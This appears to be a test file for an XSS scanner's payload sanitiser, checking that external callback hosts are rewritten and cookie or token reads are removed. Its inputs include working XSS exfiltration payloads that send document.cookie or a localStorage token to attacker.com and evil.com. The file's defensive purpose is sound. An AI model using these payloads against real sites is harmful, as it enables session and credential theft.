"""Payload safety: no third-party callbacks, no live exfiltration."""

from __future__ import annotations

from xoxss.detection.payload import catalog_by_context
from xoxss.scan.safety import (
    SAFE_CALLBACK,
    has_external_callback,
    sanitize_payload,
)


def test_callback_host_is_rewritten() -> None:
    payload = "<img src=x onerror=\"fetch('https://attacker.com/?c='+document.cookie)\">"
    cleaned = sanitize_payload(payload)
    assert "attacker.com" not in cleaned
    assert SAFE_CALLBACK in cleaned
    assert not has_external_callback(cleaned)


def test_cookie_read_is_neutered_only_with_network_sink() -> None:
    exfil = "<script>new Image().src='https://attacker.com/?c='+document.cookie</script>"
    cleaned = sanitize_payload(exfil)
    assert "document.cookie" not in cleaned

    proof = "<script>alert(document.cookie)</script>"
    assert "document.cookie" in sanitize_payload(proof)


def test_storage_read_is_neutered_with_network_sink() -> None:
    payload = "<script>fetch('//evil.com/?t='+localStorage.getItem('token'))</script>"
    cleaned = sanitize_payload(payload)
    assert "evil.com" not in cleaned
    assert "localStorage.getItem" not in cleaned


def test_sanitisation_is_idempotent() -> None:
    payload = "<script>fetch('https://attacker.com/?c='+document.cookie)</script>"
    once = sanitize_payload(payload)
    assert sanitize_payload(once) == once


def test_loading_attribute_with_external_host_is_rewritten() -> None:
    cleaned = sanitize_payload("<script src=http://xss.com/xss.js></script>")
    assert "xss.com" not in cleaned
    assert "<script src=" + SAFE_CALLBACK in cleaned


def test_frame_and_form_targets_are_rewritten() -> None:
    for payload in (
        '<iframe src="http://google.com/"></iframe>',
        '<form action="http://collect.example/post">',
    ):
        cleaned = sanitize_payload(payload)
        assert "google.com" not in cleaned
        assert "collect.example" not in cleaned
        assert SAFE_CALLBACK in cleaned


def test_xml_namespaces_are_preserved_verbatim() -> None:
    """Namespaces are not fetches; rewriting them would break every SVG payload."""
    payload = (
        '<svg xmlns="http://www.w3.org/2000/svg">'
        '<a xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="javascript:alert(1)">x</a></svg>'
    )
    assert sanitize_payload(payload) == payload


def test_local_and_relative_urls_are_untouched() -> None:
    for payload in (
        "<img src=x onerror=alert(1)>",
        "<img src='/static/logo.png'>",
        '<a href="http://example.com/page">link</a>',
    ):
        assert sanitize_payload(payload) == payload


def test_loading_attribute_rewrite_is_idempotent() -> None:
    once = sanitize_payload("<script src=http://xss.com/xss.js></script>")
    assert sanitize_payload(once) == once


def test_bundled_catalog_has_no_external_callbacks() -> None:
    vectors = catalog_by_context("html")
    assert vectors
    for payload in vectors:
        assert not has_external_callback(payload), payload[:120]
